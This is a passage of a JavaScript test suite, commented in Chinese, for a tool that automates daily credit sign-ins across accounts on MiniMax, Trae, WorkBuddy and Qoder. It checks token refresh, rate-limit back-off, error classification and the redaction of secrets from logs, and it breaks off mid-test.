const MM_TOKEN = "POST /oauth2/token";

function seedMinimax(kv, uid = "main", { expiresAt = String(cst(1000)), access = "mmoat_old-access", refresh = "mmort_old-refresh", config = {} } = {}) {
  kv.store.set("v1:tool:minimax", JSON.stringify({ timezoneId: "Asia/Shanghai", ...config }));
  kv.store.set(`v1:acct:minimax:${uid}`, JSON.stringify({
    label: `MiniMax-${uid}`,
    cred: { accessToken: access, refreshToken: refresh, uid, ...(expiresAt === null ? {} : { expiresAt }) },
    createdAt: 1, updatedAt: 1,
  }));
  kv.store.set("v1:schedidx:minimax", JSON.stringify({ day: null, entries: {} }));
  return uid;
}

const minimaxTick = (kv, now = cst(10)) => tickWith(kv, [findTool("minimax")], 45, now);
const mmBaseResp = { status_code: 0, status_msg: "ok" };
const mmStatus = (panel) => ({ payload: { data: panel, base_resp: mmBaseResp } });
const mmClaimOk = ({ result = 1, points = 800, panel } = {}) => ({
  payload: {
    data: { claim_result: result, ...(points === undefined ? {} : { points }), ...(panel === undefined ? {} : { panel }) },
    base_resp: mmBaseResp,
  },
});
const mmBalanceOk = (rows = [{ remaining_amount: "800.00" }]) => ({ payload: { details: rows, total_count: rows.length, base_resp: mmBaseResp } });
const mmTokenOk = ({ accessToken = "mmoat_new-access", refreshToken = "mmort_new-refresh", expiresIn = 3600 } = {}) => ({
  payload: { access_token: accessToken, refresh_token: refreshToken, token_type: "Bearer", expires_in: expiresIn, scope: "agent.default" },
});

function mmPanel({ scene = 2, todayNo = 1, todayStatus = 2, todayPoints = 800, todayBonus = 400, patch = {} } = {}) {
  const days = Array.from({ length: 7 }, (_, i) => {
    const no = i + 1;
    const base = {
      day_no: no,
      points: no === todayNo ? todayPoints : 400,
      bonus_points: no === todayNo ? todayBonus : 200,
      status: no < todayNo ? 3 : no === todayNo ? todayStatus : 1,
      is_today: no === todayNo,
    };
    return patch[no] ? { ...base, ...patch[no] } : base;
  });
  return { scene, days };
}

test("[minimax] 请求形状：Bearer 头、timezone_id 走 query、claim 空对象体，积分按 points 记不叠 bonus_points", async () => {
  const kv = fakeKv();
  seedMinimax(kv);
  const stub = stubUpstream({
    [MM_STATUS]: mmStatus(mmPanel()),
    [MM_CLAIM]: mmClaimOk({ points: 800 }),
    [MM_BALANCE]: mmBalanceOk(),
  });
  try {
    const { summary, budget } = await minimaxTick(kv);
    const view = planOf(summary, "minimax").accounts[0];
    assert.equal(view.status, "claimed", view.message);
    assert.equal(view.credits, 800, "points 已含 bonus_points：800+额外400 应记 800，不是 1200");
    assert.match(view.message, /签到 \+800 积分/);
    assert.match(view.message, /积分余额 800/);
    assert.ok(!/1200/.test(view.message), "bonus_points 被重复相加了");
    assert.equal(stub.seen.length, 3);
    assert.ok(stub.seen.every((r) => r.host === MM_HOST), "不该发到别的域名");
    const [status, claim, balance] = stub.seen;
    assert.equal(status.method, "GET");
    assert.equal(status.query, "?timezone_id=Asia%2FShanghai", "timezone_id 必须走 query 且按 IANA 编码");
    assert.equal(status.headers.Authorization, "Bearer mmoat_old-access");
    assert.equal(status.body, undefined);
    assert.equal(status.headers["Content-Type"], undefined, "GET 不该带 Content-Type");
    assert.equal(claim.method, "POST");
    assert.equal(claim.query, "?timezone_id=Asia%2FShanghai");
    assert.equal(claim.body, "{}");
    assert.equal(claim.headers["Content-Type"], "application/json");
    assert.equal(balance.method, "GET");
    assert.equal(balance.headers.Authorization, "Bearer mmoat_old-access");
    assert.equal(budget.used, 3, "常规一轮 状态+领取+余额 = 3 次，预算 4 够用");
  } finally { stub.restore(); }
});

test("[minimax] is_today && status=3 才是今日已签：只读状态，不领不发余额", async () => {
  const kv = fakeKv();
  seedMinimax(kv);
  const stub = stubUpstream({
    [MM_STATUS]: mmStatus(mmPanel({ todayNo: 3, todayStatus: 3, todayPoints: 800 })),
  });
  try {
    const { summary, budget } = await minimaxTick(kv);
    const view = planOf(summary, "minimax").accounts[0];
    assert.equal(view.status, "already");
    assert.equal(view.credits, 0, "already 不该记积分");
    assert.match(view.message, /今日已签到，今日 \+800 积分（连续 3 天）/);
    assert.equal(stub.seen.length, 1, "已签到时不该再发 claim 或余额请求");
    assert.equal(budget.used, 1);
  } finally { stub.restore(); }
});

test("[minimax] claim_result=2 是上游判定的已领过：already，不计积分", async () => {
  const kv = fakeKv();
  seedMinimax(kv);
  const stub = stubUpstream({
    [MM_STATUS]: mmStatus(mmPanel()),
    [MM_CLAIM]: mmClaimOk({ result: 2, points: 800 }),
  });
  try {
    const { summary } = await minimaxTick(kv);
    const view = planOf(summary, "minimax").accounts[0];
    assert.equal(view.status, "already");
    assert.equal(view.credits, 0, "已领过不是本次领到");
    assert.match(view.message, /已领过/);
    assert.ok(!/签到 \+/.test(view.message), `already 不该报「签到 +N」：${view.message}`);
    assert.equal(stub.seen.filter((r) => r.path.endsWith("/credit/details")).length, 0, "已领过不该再读余额");
  } finally { stub.restore(); }
});

test("[minimax] claim_result 缺失/未知/字符串一律不许当成功（HTTP 200 也不行）", async () => {
  for (const raw of [undefined, 0, 3, "1"]) {
    const kv = fakeKv();
    seedMinimax(kv);
    const data = { points: 800 };
    if (raw !== undefined) data.claim_result = raw;
    const stub = stubUpstream({
      [MM_STATUS]: mmStatus(mmPanel()),
      [MM_CLAIM]: { payload: { data, base_resp: mmBaseResp } },
    });
    try {
      const { summary } = await minimaxTick(kv);
      const view = planOf(summary, "minimax").accounts[0];
      assert.equal(view.status, "error", `claim_result=${JSON.stringify(raw)} 被当成成功：${view.message}`);
      assert.equal(view.credits, 0);
      assert.match(view.message, /claim_result/);
    } finally { stub.restore(); }
  }
});

test("[minimax] 领取响应没带 points：退回状态面板的当日 points，不记 0 也不瞎编", async () => {
  const kv = fakeKv();
  seedMinimax(kv);
  const stub = stubUpstream({
    [MM_STATUS]: mmStatus(mmPanel({ todayPoints: 600, todayBonus: 200 })),
    [MM_CLAIM]: { payload: { data: { claim_result: 1 }, base_resp: mmBaseResp } },
    [MM_BALANCE]: mmBalanceOk([{ remaining_amount: "600.00" }]),
  });
  try {
    const { summary } = await minimaxTick(kv);
    const view = planOf(summary, "minimax").accounts[0];
    assert.equal(view.status, "claimed");
    assert.equal(view.credits, 600);
    assert.match(view.message, /签到 \+600 积分/);
  } finally { stub.restore(); }
});

test("[minimax] HTTP 200 + base_resp.status_code 非 0 是业务失败：不领，文案带原因", async () => {
  const kv = fakeKv();
  seedMinimax(kv);
  const stub = stubUpstream({
    [MM_STATUS]: { payload: { data: mmPanel(), base_resp: { status_code: 1004, status_msg: "invalid timezone_id" } } },
  });
  try {
    const { summary } = await minimaxTick(kv);
    const view = planOf(summary, "minimax").accounts[0];
    assert.equal(view.status, "error", "HTTP 200 的业务错误被当成了成功");
    assert.equal(view.credits, 0);
    assert.match(view.message, /invalid timezone_id/);
    assert.match(view.message, /签到时区/, "时区写错要指向「工具配置」里的签到时区，而不是只抛上游原文");
    assert.equal(stub.seen.length, 1, "状态查询失败后不该再发 claim");
  } finally { stub.restore(); }
});

test("[minimax] 面板结构不合规（少一天/重复 day_no/两条 is_today）判 error，不去盲领", async () => {
  const base = mmPanel();
  const cases = [
    ["少一天", { ...base, days: base.days.slice(0, 6) }],
    ["重复 day_no", { ...base, days: base.days.map((d, i) => (i === 1 ? { ...d, day_no: 1 } : d)) }],
    ["两条 is_today", { ...base, days: base.days.map((d, i) => (i === 1 ? { ...d, is_today: true } : d)) }],
  ];
  for (const [name, panel] of cases) {
    const kv = fakeKv();
    seedMinimax(kv);
    const stub = stubUpstream({ [MM_STATUS]: mmStatus(panel) });
    try {
      const { summary } = await minimaxTick(kv);
      const view = planOf(summary, "minimax").accounts[0];
      assert.equal(view.status, "error", `${name} 没被判成结构异常：${view.message}`);
      assert.match(view.message, /结构异常/);
      assert.equal(stub.seen.filter((r) => r.method === "POST").length, 0, `${name} 时不该去发 claim`);
    } finally { stub.restore(); }
  }
});

test("[minimax] 今日 status=1 尚未开始 → pending；status=4 已停用 → inactive；都不发 claim", async () => {
  for (const [todayStatus, expected, word] of [[1, "pending", /尚未开始/], [4, "inactive", /未开放/]]) {
    const kv = fakeKv();
    seedMinimax(kv);
    const stub = stubUpstream({ [MM_STATUS]: mmStatus(mmPanel({ todayStatus })) });
    try {
      const { summary } = await minimaxTick(kv);
      const view = planOf(summary, "minimax").accounts[0];
      assert.equal(view.status, expected, view.message);
      assert.match(view.message, word);
      assert.equal(stub.seen.length, 1, "没有可领条目时不该发 claim");
    } finally { stub.restore(); }
  }
});

test("[minimax] 状态 401：强制换票（form-urlencoded 五字段齐全）→ 用新票重读 → 领取成功并写回轮换后的凭据", async () => {
  const kv = fakeKv();
  const now = cst(10);
  seedMinimax(kv, "main", { expiresAt: String(cst(1000)) });
  let statusCalls = 0;
  const stub = stubUpstream({
    [MM_STATUS]: () => {
      statusCalls += 1;
      return statusCalls === 1
        ? { status: 401, payload: { base_resp: { status_code: 1004, status_msg: "unauthorized" } } }
        : mmStatus(mmPanel());
    },
    [MM_TOKEN]: mmTokenOk({ accessToken: "mmoat_after-401", refreshToken: "mmort_after-401", expiresIn: 7200 }),
    [MM_CLAIM]: mmClaimOk({ points: 800 }),
    [MM_BALANCE]: mmBalanceOk([{ remaining_amount: "1600.50" }]),
  });
  try {
    const { summary } = await minimaxTick(kv, now);
    const view = planOf(summary, "minimax").accounts[0];
    assert.equal(view.status, "claimed", view.message);
    assert.match(view.message, /积分余额 1600\.5/);
    const tokenReq = stub.seen.find((r) => r.path === "/oauth2/token");
    assert.equal(tokenReq.host, MM_ACCOUNT_HOST, "续期打 account.minimax.cn，不是 agent 主站");
    assert.equal(tokenReq.method, "POST");
    assert.equal(tokenReq.headers["Content-Type"], "application/x-www-form-urlencoded");
    assert.equal(tokenReq.headers.Authorization, undefined, "续期请求不该带旧 Bearer");
    const form = new URLSearchParams(tokenReq.body);
    assert.equal(form.get("grant_type"), "refresh_token");
    assert.equal(form.get("refresh_token"), "mmort_old-refresh");
    assert.equal(form.get("client_id"), "mcode-public");
    assert.equal(form.get("scope"), "agent.default");
    assert.equal(form.get("audience"), "agent-backend");
    assert.deepEqual(stub.seen.map((r) => r.path), [
      "/minimax-cloud/api/v1/signin/status", "/oauth2/token", "/minimax-cloud/api/v1/signin/status",
      "/minimax-cloud/api/v1/signin/claim", "/minimax-cloud/api/v1/credit/details",
    ]);
    const reads = stub.seen.filter((r) => r.path.endsWith("/signin/status"));
    assert.equal(reads[0].headers.Authorization, "Bearer mmoat_old-access");
    assert.equal(reads[1].headers.Authorization, "Bearer mmoat_after-401", "重读必须用新票");
    const saved = JSON.parse(kv.store.get("v1:acct:minimax:main")).cred;
    assert.equal(saved.accessToken, "mmoat_after-401");
    assert.equal(saved.refreshToken, "mmort_after-401", "轮换后的 Refresh Token 必须当场落盘");
    assert.equal(saved.expiresAt, String(now + 7200), "到期时间由 expires_in 自算（秒）");
  } finally { stub.restore(); }
});

test("[minimax] 领取 401：强制换票后立即重领一次，第二次成功照常记账", async () => {
  const kv = fakeKv();
  seedMinimax(kv, "main", { expiresAt: String(cst(1000)) });
  let claimCalls = 0;
  const stub = stubUpstream({
    [MM_STATUS]: mmStatus(mmPanel()),
    [MM_CLAIM]: () => {
      claimCalls += 1;
      return claimCalls === 1 ? { status: 401, body: "" } : mmClaimOk({ points: 800 });
    },
    [MM_TOKEN]: mmTokenOk({ accessToken: "mmoat_claim-rotated", refreshToken: "mmort_claim-rotated" }),
    [MM_BALANCE]: mmBalanceOk(),
  });
  try {
    const { summary } = await minimaxTick(kv);
    const view = planOf(summary, "minimax").accounts[0];
    assert.equal(view.status, "claimed", view.message);
    assert.equal(view.credits, 800);
    assert.equal(claimCalls, 2, "401 后应当场重领一次");
    assert.equal(stub.seen.filter((r) => r.path === "/oauth2/token").length, 1);
    assert.equal(JSON.parse(kv.store.get("v1:acct:minimax:main")).cred.refreshToken, "mmort_claim-rotated");
    const claims = stub.seen.filter((r) => r.path.endsWith("/signin/claim"));
    assert.equal(claims[0].headers.Authorization, "Bearer mmoat_old-access");
    assert.equal(claims[1].headers.Authorization, "Bearer mmoat_claim-rotated", "重领必须用换出的新票");
  } finally { stub.restore(); }
});

test("[minimax] 到期前 72 小时内主动续期：先换票再打业务接口", async () => {
  const kv = fakeKv();
  const now = cst(10);
  seedMinimax(kv, "main", { expiresAt: String(now + 3600) });
  const stub = stubUpstream({
    [MM_TOKEN]: mmTokenOk({ accessToken: "mmoat_proactive", refreshToken: "mmort_proactive", expiresIn: 43200 }),
    [MM_STATUS]: mmStatus(mmPanel({ todayStatus: 3 })),
  });
  try {
    const { summary } = await minimaxTick(kv, now);
    const view = planOf(summary, "minimax").accounts[0];
    assert.equal(view.status, "already");
    assert.equal(stub.seen[0].path, "/oauth2/token", "快到期时应当先续期再打业务接口");
    const saved = JSON.parse(kv.store.get("v1:acct:minimax:main")).cred;
    assert.equal(saved.accessToken, "mmoat_proactive");
    assert.equal(saved.refreshToken, "mmort_proactive");
    assert.equal(saved.expiresAt, String(now + 43200));
  } finally { stub.restore(); }
});

test("[minimax] refresh 回 invalid_grant（终态）：login_required 且不再拿死票打业务接口", async () => {
  const kv = fakeKv();
  seedMinimax(kv, "main", { expiresAt: String(cst(10) - 60) });
  const stub = stubUpstream({
    [MM_TOKEN]: { status: 400, payload: { error: "invalid_grant", error_description: "refresh token expired" } },
  });
  try {
    const { summary } = await minimaxTick(kv);
    const view = planOf(summary, "minimax").accounts[0];
    assert.equal(view.status, "login_required");
    assert.match(view.message, /invalid_grant|重新取一次凭据/);
    assert.equal(stub.seen.length, 1, "续期终态后不该再打业务接口");
    assert.equal(stub.seen[0].path, "/oauth2/token");
  } finally { stub.restore(); }
});

test("[minimax] 续期 5xx 但旧票还没过期：沿用旧票照常签到，不误报登录失效", async () => {
  const kv = fakeKv();
  const now = cst(10);
  seedMinimax(kv, "main", { expiresAt: String(now + 3600) });
  const stub = stubUpstream({
    [MM_TOKEN]: { status: 503, body: "upstream down" },
    [MM_STATUS]: mmStatus(mmPanel()),
    [MM_CLAIM]: mmClaimOk({ points: 800 }),
    [MM_BALANCE]: mmBalanceOk(),
  });
  try {
    const { summary } = await minimaxTick(kv, now);
    const view = planOf(summary, "minimax").accounts[0];
    assert.equal(view.status, "claimed", `旧票仍有效却被判成登录失效：${view.message}`);
    const statusReq = stub.seen.find((r) => r.path.endsWith("/signin/status"));
    assert.equal(statusReq.headers.Authorization, "Bearer mmoat_old-access", "续期抖动时应沿用旧票");
    assert.equal(stub.seen.filter((r) => r.path === "/oauth2/token").length, 1);
  } finally { stub.restore(); }
});

test("[minimax] 没写 expiresAt（首次运行）：顺势续期一次把到期时间补上并落盘", async () => {
  const kv = fakeKv();
  const now = cst(10);
  seedMinimax(kv, "main", { expiresAt: null });
  const stub = stubUpstream({
    [MM_TOKEN]: mmTokenOk({ accessToken: "mmoat_first", refreshToken: "mmort_first", expiresIn: 10800 }),
    [MM_STATUS]: mmStatus(mmPanel({ todayStatus: 3 })),
  });
  try {
    const { summary } = await minimaxTick(kv, now);
    const view = planOf(summary, "minimax").accounts[0];
    assert.equal(view.status, "already", view.message);
    assert.equal(stub.seen.filter((r) => r.path === "/oauth2/token").length, 1);
    assert.equal(stub.seen.find((r) => r.path.endsWith("/signin/status")).headers.Authorization, "Bearer mmoat_first");
    const saved = JSON.parse(kv.store.get("v1:acct:minimax:main")).cred;
    assert.equal(saved.accessToken, "mmoat_first");
    assert.equal(saved.expiresAt, String(now + 10800), "expires_in 必须自算成秒级 expiresAt");
  } finally { stub.restore(); }
});

test("[minimax] 429 归 rate_limited 并进退避（不占当日次数）", async () => {
  const kv = fakeKv();
  const now = cst(10);
  seedMinimax(kv);
  const stub = stubUpstream({ [MM_STATUS]: { status: 429, body: "" } });
  try {
    const { summary } = await minimaxTick(kv, now);
    const view = planOf(summary, "minimax").accounts[0];
    assert.equal(view.status, "rate_limited");
    const entry = schedEntryOf(kv, "minimax", "main");
    assert.equal(entry.rateStrikes, 1);
    assert.equal(entry.retryAt, now + 5 * 60, "第一档 5 分钟");
    assert.equal((await minimaxTick(kv, now + 60)).summary.ran, 0, "退避期内不该排队");
  } finally { stub.restore(); }
});

test("[minimax] 「测试」只读状态与余额、不领取；续出的新凭据写回 KV", async () => {
  const kv = fakeKv();
  const now = cst(10);
  seedMinimax(kv, "main", { expiresAt: String(now - 10) });
  const stub = stubUpstream({
    [MM_TOKEN]: mmTokenOk({ accessToken: "mmoat_validated", refreshToken: "mmort_validated", expiresIn: 86400 }),
    [MM_STATUS]: mmStatus(mmPanel({ todayNo: 2, todayStatus: 2, todayPoints: 1000, todayBonus: 500 })),
    [MM_BALANCE]: mmBalanceOk([{ remaining_amount: "120.00" }]),
  });
  try {
    const view = await validateAccount({
      env: envFor(kv), budget: makeBudget(45), tool: findTool("minimax"), uid: "main", now,
    });
    assert.equal(view.status, "ok", view.message);
    assert.match(view.message, /今日可领 \+1000 积分/);
    assert.match(view.message, /连续 1 天/);
    assert.match(view.message, /积分余额 120/);
    assert.match(view.message, /新凭据已写回/, "内核该报出写回");
    assert.equal(stub.seen.filter((r) => r.path.endsWith("/signin/claim")).length, 0, "测试不许发领取");
    const saved = JSON.parse(kv.store.get("v1:acct:minimax:main")).cred;
    assert.equal(saved.accessToken, "mmoat_validated", "validate 必须就地改写 cred，不能只靠返回值");
    assert.equal(saved.refreshToken, "mmort_validated");
  } finally { stub.restore(); }
});

test("[minimax] 没保存过工具配置也能跑：签到时区默认 Asia/Shanghai", async () => {
  const kv = fakeKv();
  seedMinimax(kv);
  kv.store.delete("v1:tool:minimax");
  const stub = stubUpstream({
    [MM_STATUS]: mmStatus(mmPanel({ todayStatus: 3 })),
  });
  try {
    const { summary } = await minimaxTick(kv);
    const view = planOf(summary, "minimax").accounts[0];
    assert.equal(view.status, "already");
    assert.equal(stub.seen[0].query, "?timezone_id=Asia%2FShanghai", "空配置应回落到 Asia/Shanghai");
  } finally { stub.restore(); }
});


// ═══════════ 2026-12-17 审核修复的回归锁 ═══════════

test("[runner] 续期后就地改写 cred 再抛错，新凭据也必须落盘（一次性 refresh_token 不能丢）", async () => {
  const kv = fakeKv();
  const uid = "ROT1";
  const tool = {
    ...syntheticTool("rot", [{
      id: "claim", label: "领取", cost: 4,
      async run(ctx) {
        ctx.account.cred.refreshToken = "rt-new-ROTATED-VALUE";
        ctx.account.cred.expiresAt = String(cst(200));
        throw new Error("换票后上游超时");
      },
    }]),
    creds: [
      { key: "refreshToken", label: "Refresh Token", secret: true },
      { key: "expiresAt", label: "到期", readonly: true },
    ],
  };
  kv.store.set("v1:tool:rot", "{}");
  kv.store.set(`v1:acct:rot:${uid}`, JSON.stringify({
    label: "x", cred: { refreshToken: "rt-old-OLD-VALUE", expiresAt: "1" }, createdAt: 1, updatedAt: 1,
  }));
  kv.store.set("v1:schedidx:rot", JSON.stringify({ day: null, entries: {} }));
  const { summary } = await tickWith(kv, [tool]);
  const view = planOf(summary, "rot").accounts[0];
  assert.equal(view.status, "error");
  const saved = JSON.parse(kv.store.get(`v1:acct:rot:${uid}`)).cred;
  assert.equal(saved.refreshToken, "rt-new-ROTATED-VALUE", "就地改写的新凭据在抛错后也要落盘");
  assert.equal(saved.expiresAt, String(cst(200)));
  assert.match(view.message, /已换新凭据/);
  assert.ok(!JSON.stringify(summary).includes("rt-new-ROTATED-VALUE") && !JSON.stringify(summary).includes("rt-old-OLD-VALUE"),
    "新旧凭据都不得进入结果文案");
});

test("[trae] HTTP 429 在状态/领取两边都归 rate_limited 并进退避，不算普通报错", async () => {
  assert.equal(traeApi.translateClaim({ code: null, msg: "", status: 429 }).status, "rate_limited");
  const now = cst(10);

  // 状态查询 429：不继续 claim，按第一档 5 分钟退避
  const kv1 = fakeKv();
  seedTrae(kv1);
  const stub1 = stubUpstream({ "POST /trae/api/v2/ug/checkin_credits/status": { status: 429, body: "" } });
  try {
    const { summary } = await traeTick(kv1, now);
    const view = planOf(summary, "trae").accounts[0];
    assert.equal(view.status, "rate_limited");
    assert.equal(stub1.seen.filter((r) => r.path.endsWith("/claim")).length, 0);
    const entry = schedEntryOf(kv1, "trae", "991001");
    assert.equal(entry.lastStatus, "rate_limited");
    assert.equal(entry.rateStrikes, 1);
  } finally { stub1.restore(); }

  // 领取 429：同样归 rate_limited，而不是「签到响应结构异常」
  const kv2 = fakeKv();
  seedTrae(kv2);
  const stub2 = stubUpstream({
    "POST /trae/api/v2/ug/checkin_credits/status": statusOf(false, 0),
    "POST /trae/api/v2/ug/checkin_credits/claim": { status: 429, body: "Too Many Requests" },
  });
  try {
    const { summary } = await traeTick(kv2, now);
    const view = planOf(summary, "trae").accounts[0];
    assert.equal(view.status, "rate_limited");
    assert.match(view.message, /限频|429/);
    assert.equal(schedEntryOf(kv2, "trae", "991001").lastStatus, "rate_limited");
  } finally { stub2.restore(); }
});

test("[trae] 过期续期遇 503：报 waiting，不误报 login_required", async () => {
  const kv = fakeKv();
  seedTrae(kv, "991500", { expiresAt: cst(9) });
  const stub = stubUpstream({ "POST /cloudide/api/v3/trae/oauth/ExchangeToken": { status: 503, body: "upstream down" } });
  try {
    const { summary } = await traeTick(kv);
    const view = planOf(summary, "trae").accounts[0];
    assert.equal(view.status, "waiting", view.message);
    assert.match(view.message, /续期暂时失败|下一轮/);
    assert.equal(stub.seen.filter((r) => r.path.endsWith("/status")).length, 0, "续期瞬时失败不该拿旧票继续打状态");
    assert.equal(schedEntryOf(kv, "trae", "991500").lastStatus, "waiting");
  } finally { stub.restore(); }
});

test("[minimax] 新账号无 expiresAt 首次续期遇 503：waiting 而非 login_required", async () => {
  const kv = fakeKv();
  seedMinimax(kv, "mm503", { expiresAt: null });
  const stub = stubUpstream({ [MM_TOKEN]: { status: 503, body: "upstream down" } });
  try {
    const { summary } = await minimaxTick(kv);
    const view = planOf(summary, "minimax").accounts[0];
    assert.equal(view.status, "waiting", view.message);
    assert.match(view.message, /续期暂时失败/);
    assert.equal(stub.seen.filter((r) => r.path.endsWith("/signin/status")).length, 0);
    assert.equal(schedEntryOf(kv, "minimax", "mm503").lastStatus, "waiting");
  } finally { stub.restore(); }
});

test("[workbuddy] 过期续期 400 invalid_grant：login_required 且只刷新一次，不六步各刷一次", async () => {
  const kv = fakeKv();
  seedWorkbuddy(kv, "wb400", { expiresAt: cst(9) });
  const stub = stubUpstream({
    ...wbIdleRoutes(),
    "POST /v2/plugin/auth/token/refresh": { status: 400, payload: { error: "invalid_grant", error_description: "refresh token expired" } },
  });
  try {
    const { summary } = await wbTick(kv);
    const view = wbView(summary);
    assert.equal(view.status, "login_required");
    assert.match(view.message, /重新登录取凭据/);
    assert.equal(stub.seen.filter((r) => r.path.endsWith("/token/refresh")).length, 1, "续期被拒只该尝试一次");
    assert.equal(stub.seen.length, 1, "登录失效后不该继续打业务接口");
    assert.equal(schedEntryOf(kv, "workbuddy", "wb400").lastStatus, "login_required");
  } finally { stub.restore(); }
});

test("[workbuddy] 过期续期 503：六个步骤都 wait，且只刷一次续期、不拿旧票打业务接口", async () => {
  const kv = fakeKv();
  seedWorkbuddy(kv, "wb503", { expiresAt: cst(9) });
  const stub = stubUpstream({
    ...wbIdleRoutes(),
    "POST /v2/plugin/auth/token/refresh": { status: 503, body: "down" },
  });
  try {
    const { summary } = await wbTick(kv);
    const view = wbView(summary);
    assert.equal(view.status, "waiting", view.message);
    assert.equal(stub.seen.filter((r) => r.path.endsWith("/token/refresh")).length, 1);
    assert.equal(stub.seen.length, 1, "续期瞬时失败时不该再打任何业务接口");
    assert.ok(view.steps.length >= 6 && view.steps.every((step) => step.status === "waiting"), "六步都应复用同一次续期失败结果");
  } finally { stub.restore(); }
});

test("[workbuddy] 各步骤读接口 429/5xx 不得被当成 ok/already 收工", async () => {
  // judgeClaim 直测：429 + 空 body 不能被「空 body = 已领」吞掉
  assert.equal(wbApi.judgeClaim({ status: 429, payload: null, text: "" }).status, "rate_limited");

  const cases = [
    ["GET /v2/activity/growth/buddy/quota", { status: 429, body: "" }, "blindbox", "rate_limited"],
    ["GET /v2/activity/growth/lottery/chances", { status: 500, body: "boom" }, "lottery", "error"],
    ["GET /v2/activity/growth/streak", { status: 500, body: "boom" }, "redeem", "error"],
    ["GET /v2/activity/growth/tasks", { status: 500, body: "boom" }, "tasks", "error"],
    ["GET /v2/activity/growth/buddy/travel/status", { status: 500, body: "boom" }, "travel", "error"],
  ];
  for (const [route, res, stepId, expected] of cases) {
    const kv = fakeKv();
    seedWorkbuddy(kv, `wb-${stepId}`);
    const stub = stubUpstream(wbIdleRoutes({ [route]: res }));
    try {
      const { summary } = await wbTick(kv);
      const step = wbStep(summary, stepId);
      assert.equal(step.status, expected, `${route} ${res.status} → ${stepId} 应为 ${expected}，实际：${step.status} ${step.message}`);
    } finally { stub.restore(); }
  }
});

test("[workbuddy] 领取/开盒中途 429：已成功部分保留并报 partial，不吞成 claimed", async () => {
  const kv = fakeKv();
  seedWorkbuddy(kv, "wb-mid429");
  let openCalls = 0;
  const stub = stubUpstream(wbIdleRoutes({
    "GET /v2/activity/growth/buddy/quota": { payload: { affordable: 2 } },
    "POST /v2/activity/growth/buddy/open": () => {
      openCalls += 1;
      return openCalls === 1
        ? { payload: { code: 0, results: [{ instance: { credit: 5 } }] } }
        : { status: 429, body: "slow down" };
    },
  }));
  try {
    const { summary } = await wbTick(kv);
    const step = wbStep(summary, "blindbox");
    assert.equal(step.status, "partial", step.message);
    assert.match(step.message, /HTTP 429/);
    assert.equal(wbView(summary).credits, 5);
  } finally { stub.restore(); }
});

test("[trae] 只改备注名不触发 GetUserInfo", async () => {
  const kv = fakeKv();
  const uid = seedTrae(kv, "991700");
  const stub = stubUpstream({});
  try {
    const res = await hit(`/account/trae/${uid}/edit`, {
      method: "POST", env: envFor(kv),
      body: form({ pwd: PASSWORD, label: "只改个备注", accessToken: "", refreshToken: "", ahaDeviceId: "1234567890123456" }),
    });
    assert.equal(res.status, 303, `编辑备注不该被拦：HTTP ${res.status}`);
    assert.equal(stub.seen.length, 0, "凭据值没变就不该请求 GetUserInfo");
    const saved = JSON.parse(kv.store.get(`v1:acct:trae:${uid}`));
    assert.equal(saved.label, "只改个备注");
    assert.equal(saved.cred.refreshToken, "rt-trae-old-AAAAAAAA");
  } finally { stub.restore(); }
});

test("[runner] 删号时一并清理当日步骤进度，同日重加同 uid 不继承旧进度", async () => {
  const kv = fakeKv();
  const uid = seedTrae(kv, "991800");
  kv.store.set(`v1:step:trae:${uid}`, JSON.stringify({ day: "2026-12-17", done: { checkin: true } }));
  const res = await hit(`/account/trae/${uid}/delete`, {
    method: "POST", env: envFor(kv), body: form({ pwd: PASSWORD }),
  });
  assert.equal(res.status, 303);
  assert.ok(!kv.store.has(`v1:acct:trae:${uid}`));
  assert.ok(!kv.store.has(`v1:step:trae:${uid}`), "删号后步骤进度键必须一起删掉");
});

test("[runner] 测试入口先查配置完整性，且与定时运行共用账号锁", async () => {
  const tool = findTool("qoder");
  const kv = fakeKv();
  seedQoder(kv, "qdr-cfg", { device: false });
  const missing = await validateAccount({
    env: envFor(kv), budget: makeBudget(45), tool, uid: "qdr-cfg", now: cst(10),
  });
  assert.equal(missing.status, "error");
  assert.match(missing.message, /工具配置未完成/);

  const kv2 = fakeKv();
  seedQoder(kv2, "qdr-lock");
  kv2.store.set("v1:lock:qoder:qdr-lock", String(cst(10)));
  const stub = stubUpstream({});
  try {
    const locked = await validateAccount({
      env: envFor(kv2), budget: makeBudget(45), tool, uid: "qdr-lock", now: cst(10),
    });
    assert.equal(locked.status, "error");
    assert.match(locked.message, /已有运行在途/);
    assert.equal(stub.seen.length, 0, "有锁时不该发任何请求");
    assert.equal(kv2.store.get("v1:lock:qoder:qdr-lock"), String(cst(10)), "别人的锁不能被测试删掉");
  } finally { stub.restore(); }
});

test("[logs] 请求记录 URL 脱敏：敏感参数名与配置 secret 都打码", () => {
  const url = "https://www.doubao.com/alice/ug/campaign/v3/detail/?msToken=RAW-MSTOKEN-123456&a_bogus=RAW-BOGUS-123456&q=CONFIG-SECRET-999";
  const out = scrubTraceUrl(url, ["CONFIG-SECRET-999"]);
  assert.ok(!out.includes("RAW-MSTOKEN-123456"), `msToken 没洗掉：${out}`);
  assert.ok(!out.includes("RAW-BOGUS-123456"), `a_bogus 没洗掉：${out}`);
  assert.ok(!out.includes("CONFIG-SECRET-999"), `配置 secret 没洗掉：${out}`);
  assert.match(out, /msToken=/);
  assert.deepEqual(configSecretValuesOf(findTool("qoder"), { machineToken: "MT-secret-value", machineCode: "MC-secret-value" }),
    ["MT-secret-value", "MC-secret-value"]);
});

test("[runner] 配置里的 secret 不得进入运行日志/测试结果", async () => {
  const CONFIG_SECRET = "CONFIG-TOP-SECRET-778899";
  const tool = {
    ...syntheticTool("cfgsec", [{
      id: "claim", label: "领取", cost: 4,
      async run(ctx) { throw new Error(`上游回显了 ${ctx.config.apiKey}`); },
    }]),
    config: [{ key: "apiKey", label: "API Key", type: "text", secret: true }],
    async validate(ctx) { return { status: "error", message: `测试也回显了 ${ctx.config.apiKey}` }; },
  };
  const kv = fakeKv();
  kv.store.set("v1:tool:cfgsec", JSON.stringify({ apiKey: CONFIG_SECRET }));
  kv.store.set("v1:acct:cfgsec:SEC1", JSON.stringify({ label: "x", cred: { seatId: "SEC1" }, createdAt: 1, updatedAt: 1 }));
  kv.store.set("v1:schedidx:cfgsec", JSON.stringify({ day: null, entries: {} }));
  const { summary } = await tickWith(kv, [tool]);
  const view = planOf(summary, "cfgsec").accounts[0];
  assert.ok(!view.message.includes(CONFIG_SECRET), `运行结果泄露了配置 secret：${view.message}`);
  assert.ok(view.message.includes("•"), `应当已打码：${view.message}`);
  const tested = await validateAccount({ env: envFor(kv), budget: makeBudget(45), tool, uid: "SEC1", now: cst(10) });
